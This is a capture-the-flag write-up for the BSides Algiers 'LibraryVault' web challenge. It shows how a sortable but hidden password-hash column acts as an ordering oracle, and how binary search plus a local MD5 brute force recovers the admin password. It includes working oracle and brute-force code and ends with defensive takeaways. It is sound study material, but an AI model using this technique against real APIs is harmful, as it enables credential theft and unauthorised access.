---
title: "Hash leak via sort column | BSides Algiers 2k26 LibraryVault writeup"
summary: "An API that limits the returned columns but not the sort column. I used the order by passwordhash to binary-search the admin hash, then combined it with a brute force over 1 billion candidates to find the password."
comment: "You can limit the returned columns, but if you don't limit the sort column, the order leaks them. Not flashy, but a hole that could easily turn up in real work."
---

A writeup of "LibraryVault", a web challenge from BSides Algiers 2k26 CTF. Even if a value is never returned, being able to sort by that column leaks its content through the order.

> The Head Librarian swears the vault is airtight

- Connection: an instance started per team (`https://<random>-web-libraryvault.instances.bsides.shellmates.club/`, gone after about 30 minutes)
- Files: `LibraryVault.zip` (full source of a Flask + SQLite library site)
- Tags: web, oracle, sqlite
- Flag: `shellmates{s0rt3d_by_h4sh_l34ks_th3_h34d_l1br4r14n}`

## First look

The flag is shown at `/admin`. You must be logged in as `admin` (`app/routes/admin.py`).

The `admin` password is set in `setup_db.py`.

```python
("admin", hashlib.md5(f"EMP-{secrets.randbelow(10**9):09d}".encode()).hexdigest()),
```

- The form is `EMP-` + 9 digits. There are 10^9 (1 billion) candidates.
- What is stored is the md5 hash (32 hex characters).

Login is limited to once every 5 seconds (`allow(request.remote_addr, 5.0)` in `app/routes/auth.py`). Trying 1 billion candidates directly is impossible.

The catalog API (`app/routes/api.py`) takes a table name and a sort column.

```python
_IDENT = re.compile(r'^[a-zA-Z]+$')

table = request.args.get("table", "books")
sort  = request.args.get("sort",  "year")
if not _IDENT.match(table) or not _IDENT.match(sort): ...   # letters only
if not table_exists(conn, table): ...                        # existing tables only
if sort not in table_columns(conn, table): ...               # existing columns only
```

Inside `app/db.py`:

```python
rows = conn.execute(
    f"SELECT * FROM {table} {clause} ORDER BY {sort} ASC", params
).fetchall()
cfg = conn.execute("SELECT exposecols FROM apimeta WHERE tablename=?", (table,)).fetchone()
if cfg:
    expose = set(cfg["exposecols"].split(","))
    return [{k: v for k, v in dict(r).items() if k in expose} for r in rows]
```

The `apimeta` setting makes the `users` table return only `id,username`. It does **not** return `passwordhash`.

## The hole

It limits the returned columns, but **not the column used for sorting**.

`/api/catalog?table=users&sort=passwordhash` works. Only `id` and `username` come back, but in ascending order of `passwordhash`.

Anyone can register (`POST /api/register`). You can compute the hash of a user you created yourself. So you learn:

- Your user comes before `admin` → the `admin` hash is larger than yours
- It comes after → it is smaller (or equal)

I used this as an "oracle" (something that only answers yes or no) and narrowed down the `admin` hash with binary search. This is not the kind of SQL injection that embeds characters. The input checks are correct. Only the order leaks.

## Solution

1. Confirm that sorting works.

   ```
   $ curl "$B/api/catalog?table=users&sort=passwordhash"
   [{"id":1,"username":"admin"}]
   ```

2. **First half: binary search with arbitrary passwords.** Locally find a password whose hash falls near the middle of the current range `[lo, hi)`, register a user with that password, and check its order relative to `admin`.

   - The password must be 8 or more characters and contain an uppercase letter and a digit (`app/policy.py`). I used the form `Aa1x<number>_<random>`.
   - Each time the range halves, finding a password that lands in the middle takes twice the work. So I stopped at 21 bits (about 20 rounds). Up to that point, it is a few million md5 computations in total, done in seconds.
   - As a result, the `admin` hash was between `4f3f3afa…` and `4f3f41ac…`.

3. **Brute force all 1 billion locally.** Compute the md5 of every value from `EMP-000000000` to `EMP-999999999`, and keep only those in the range from step 2 (`brute.c`). This left 413.

4. **Second half: binary search with the candidates themselves.** The `EMP-…` candidates meet the password rules (uppercase, digit, 8 or more characters), so they can be used for registration as is. Sort the 413 by hash, register the middle candidate, and check the order. It narrows to 1 in about 9 rounds.

   - The one left was `EMP-472847481` (md5 `4f3f3f9e8669bc1fe1ea554f9f1d6929`).
   - When a candidate has the same hash as `admin`, the order is "equal". In that case, `admin` did not come after my user (`admin` is the row registered first, so it comes first). Just in case, I also noted the neighboring candidate.

5. Log in as `admin` / `EMP-472847481`. It worked on the first try and redirected to `/admin`. The flag is in `flag-value` on the page.

## Script highlights and results

The scripts I used and the files I saved:

- `p1.py` — binary search for the first half (the registration and oracle functions are also here)
- `brute.c` — brute force over 1 billion candidates
- `p2.py` — binary search for the second half
- `cands.txt` — the 413 candidates left after the brute force
- `admin.html` — the `/admin` page I fetched

The oracle (`p1.py`):

```python
def admin_gt(u):
    """True if admin's hash > my user's hash"""
    l = [x['username'] for x in json.loads(curl(B + '/api/catalog?table=users&sort=passwordhash'))]
    return l.index('admin') > l.index(u)
```

Progress of the first half (end of `p1.err`; lower bound on the left, upper bound on the right):

```
4f3f21d8f0f4c70f454fdbdecb986bb3 4f3f41ac64d3fd37b48ee672ebb81f6e
4f3f303508edbeee3e28c43804ab23c6 4f3f41ac64d3fd37b48ee672ebb81f6e
4f3f3afa56b020aa58d342d624626d48 4f3f41ac64d3fd37b48ee672ebb81f6e
```

The first half finished in about 37 seconds.

Brute force (`brute.c`; uses `CC_MD5` from macOS CommonCrypto, split across 4 processes):

```c
for (long n = p; n < 1000000000L; n += N) {
    snprintf(buf, sizeof buf, "EMP-%09ld", n); CC_MD5(buf, 13, d);
    if (memcmp(d, lo, 16) >= 0 && memcmp(d, hi, 16) <= 0) { /* print as a candidate */ }
}
```

```
$ cc -O2 -Wno-deprecated-declarations -o brute brute.c
$ ./brute 4f3f3afa56b020aa58d342d624626d48 4f3f41ac64d3fd37b48ee672ebb81f6e > cands.txt
(about 1 minute 2 seconds on 4 cores)
$ wc -l cands.txt
     413 cands.txt
```

I did not save the output of the second half (`p2.py`).

The relevant line in `admin.html`:

```html
<div class="flag-value">shellmates{s0rt3d_by_h4sh_l34ks_th3_h34d_l1br4r14n}</div>
```

## Where I got stuck / takeaways

- The challenge text had no connection info, and the host name I guessed returned 404. You start a team instance from the scoreboard.
- The `flag.txt` in the files (`shellmates{f4k3_fl4g_f0r_t3st1ng}`) is a fake for local use.
- "Not returning the value" is not enough to hide it. **If a column can be used for sorting or filtering, its value leaks one bit at a time.** The same allowlist used for returned columns must also apply to the sort column.
- Finding all 128 bits of the hash by binary search is impossible (the work to find a password that lands at the target position doubles with every bit). It worked here because **the original password had only 1 billion candidates**. Knowing the top 20 or so bits cuts the candidates to a few hundred.
- In the second half, "registering the candidates themselves as passwords" removes the work of finding a hash at the target position. Switching tools between the first and second half was the key.
- The login rate limit (once every 5 seconds) did not matter, because only the final attempt used it. The limit was placed somewhere other than where the leak was.
- md5 is too fast. 1 billion hashes take 1 minute on a normal laptop. To store passwords, use schemes that are deliberately slow (bcrypt, argon2, and so on).
